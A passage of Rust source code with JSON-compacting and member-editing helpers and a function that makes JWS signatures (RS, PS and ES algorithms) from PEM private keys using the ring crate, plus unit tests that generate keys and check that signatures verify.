            &ring::signature::RSA_PKCS1_2048_8192_SHA256,
            &public,
        )
        .verify(input.as_bytes(), &b64d(sig).unwrap())
        .unwrap();
    }

    #[test]
    fn keys_are_read_from_a_set_or_a_single_jwk() {
        let one = serde_json::json!({"kty": "RSA", "n": "AQAB", "e": "AQAB"});
        assert_eq!(rsa_keys_in(&one).len(), 1);
        let set = serde_json::json!({"keys": [one, {"kty": "EC"}]});
        assert_eq!(rsa_keys_in(&set).len(), 1);
    }
}

/// `text` without the white space between its JSON tokens. Order, escapes
/// and number spelling are untouched.
pub fn compact(text: &str) -> Result<String, serde_json::Error> {
    serde_json::from_str::<serde::de::IgnoredAny>(text)?;
    let mut out = String::with_capacity(text.len());
    let (mut quoted, mut escaped) = (false, false);
    for c in text.chars() {
        if quoted {
            out.push(c);
            if escaped {
                escaped = false;
            } else if c == '\\' {
                escaped = true;
            } else if c == '"' {
                quoted = false;
            }
        } else if !c.is_ascii_whitespace() {
            quoted = c == '"';
            out.push(c);
        }
    }
    Ok(out)
}

/// The members of a compact JSON object, as written.
pub fn members(object: &str) -> Vec<&str> {
    let Some(inner) = object.strip_prefix('{').and_then(|o| o.strip_suffix('}')) else {
        return Vec::new();
    };
    let mut out = Vec::new();
    let (mut quoted, mut escaped, mut depth, mut from) = (false, false, 0i32, 0);
    for (i, c) in inner.char_indices() {
        if quoted {
            if escaped {
                escaped = false;
            } else if c == '\\' {
                escaped = true;
            } else if c == '"' {
                quoted = false;
            }
            continue;
        }
        match c {
            '"' => quoted = true,
            '{' | '[' => depth += 1,
            '}' | ']' => depth -= 1,
            ',' if depth == 0 => {
                out.push(&inner[from..i]);
                from = i + 1;
            }
            _ => {}
        }
    }
    if !inner.is_empty() {
        out.push(&inner[from..]);
    }
    out
}

/// The compact object with member `name` set to the JSON text `value`, in
/// its old place or at the end.
pub fn set_member(object: &str, name: &str, value: &str) -> String {
    let quoted = serde_json::Value::from(name).to_string();
    let new = format!("{quoted}:{value}");
    let mut list: Vec<String> = members(object).into_iter().map(str::to_string).collect();
    let prefix = format!("{quoted}:");
    match list.iter_mut().find(|m| m.starts_with(&prefix)) {
        Some(m) => *m = new,
        None => list.push(new),
    }
    format!("{{{}}}", list.join(","))
}

/// Why a JWT could not be signed.
#[derive(Clone, Debug, PartialEq, Eq)]
pub struct SignError(pub String);

impl std::fmt::Display for SignError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        f.write_str(&self.0)
    }
}

impl std::error::Error for SignError {}

impl From<&str> for SignError {
    fn from(s: &str) -> SignError {
        SignError(s.to_string())
    }
}

impl From<String> for SignError {
    fn from(s: String) -> SignError {
        SignError(s)
    }
}

/// The DER inside a PEM block (`-----BEGIN ...-----` lines dropped), or the
/// text itself base64-decoded when it has no armour.
fn pem_der(pem: &str) -> Option<(Vec<u8>, bool)> {
    let pkcs1 = pem.contains("BEGIN RSA PRIVATE KEY");
    let body: String = pem
        .lines()
        .map(str::trim)
        .filter(|l| !l.starts_with("-----") && !l.is_empty())
        .collect();
    crate::util::b64_decode(&body).ok().map(|d| (d, pkcs1))
}

/// A JWS signature over `data` with an asymmetric algorithm (RS256/384/512,
/// PS256/384/512, ES256, ES384) and a PEM private key (PKCS#8, or PKCS#1
/// for RSA). `Err` says what is wrong.
pub fn sign_asymmetric(alg: &str, pem: &str, data: &[u8]) -> Result<Vec<u8>, SignError> {
    use ring::signature as sig;
    let rng = ring::rand::SystemRandom::new();
    let (der, pkcs1) = pem_der(pem).ok_or("the private key is not PEM or base64")?;
    let rsa: Option<&'static dyn sig::RsaEncoding> = match alg {
        "RS256" => Some(&sig::RSA_PKCS1_SHA256),
        "RS384" => Some(&sig::RSA_PKCS1_SHA384),
        "RS512" => Some(&sig::RSA_PKCS1_SHA512),
        "PS256" => Some(&sig::RSA_PSS_SHA256),
        "PS384" => Some(&sig::RSA_PSS_SHA384),
        "PS512" => Some(&sig::RSA_PSS_SHA512),
        _ => None,
    };
    if let Some(padding) = rsa {
        let key = if pkcs1 {
            sig::RsaKeyPair::from_der(&der)
        } else {
            sig::RsaKeyPair::from_pkcs8(&der)
        }
        .map_err(|e| SignError(format!("not an RSA private key: {e}")))?;
        let mut out = vec![0; key.public().modulus_len()];
        key.sign(padding, &rng, data, &mut out)
            .map_err(|_| SignError::from("RSA signing failed"))?;
        return Ok(out);
    }
    let ec: &'static sig::EcdsaSigningAlgorithm = match alg {
        "ES256" => &sig::ECDSA_P256_SHA256_FIXED_SIGNING,
        "ES384" => &sig::ECDSA_P384_SHA384_FIXED_SIGNING,
        other => return Err(format!("{other} is not a supported signing algorithm").into()),
    };
    let key = sig::EcdsaKeyPair::from_pkcs8(ec, &der, &rng)
        .map_err(|e| SignError(format!("not a PKCS#8 EC private key for {alg}: {e}")))?;
    key.sign(&rng, data)
        .map(|s| s.as_ref().to_vec())
        .map_err(|_| SignError::from("ECDSA signing failed"))
}

#[cfg(test)]
mod sign_tests {
    use super::*;
    use ring::signature::{self as sig, KeyPair};

    #[test]
    fn an_es256_signature_verifies_and_bad_keys_are_refused() {
        let rng = ring::rand::SystemRandom::new();
        let pkcs8 =
            sig::EcdsaKeyPair::generate_pkcs8(&sig::ECDSA_P256_SHA256_FIXED_SIGNING, &rng).unwrap();
        let pem = format!(
            "-----BEGIN PRIVATE KEY-----\n{}\n-----END PRIVATE KEY-----\n",
            crate::util::b64_encode(pkcs8.as_ref())
        );
        let got = sign_asymmetric("ES256", &pem, b"a.b").unwrap();
        let key = sig::EcdsaKeyPair::from_pkcs8(
            &sig::ECDSA_P256_SHA256_FIXED_SIGNING,
            pkcs8.as_ref(),
            &rng,
        )
        .unwrap();
        sig::UnparsedPublicKey::new(&sig::ECDSA_P256_SHA256_FIXED, key.public_key().as_ref())
            .verify(b"a.b", &got)
            .unwrap();
        assert!(
            sign_asymmetric("RS256", &pem, b"x").is_err(),
            "an EC key is not an RSA key"
        );
        assert!(sign_asymmetric("ES256", "not a key", b"x").is_err());
        assert!(sign_asymmetric("EdDSA", &pem, b"x").is_err());
    }
}
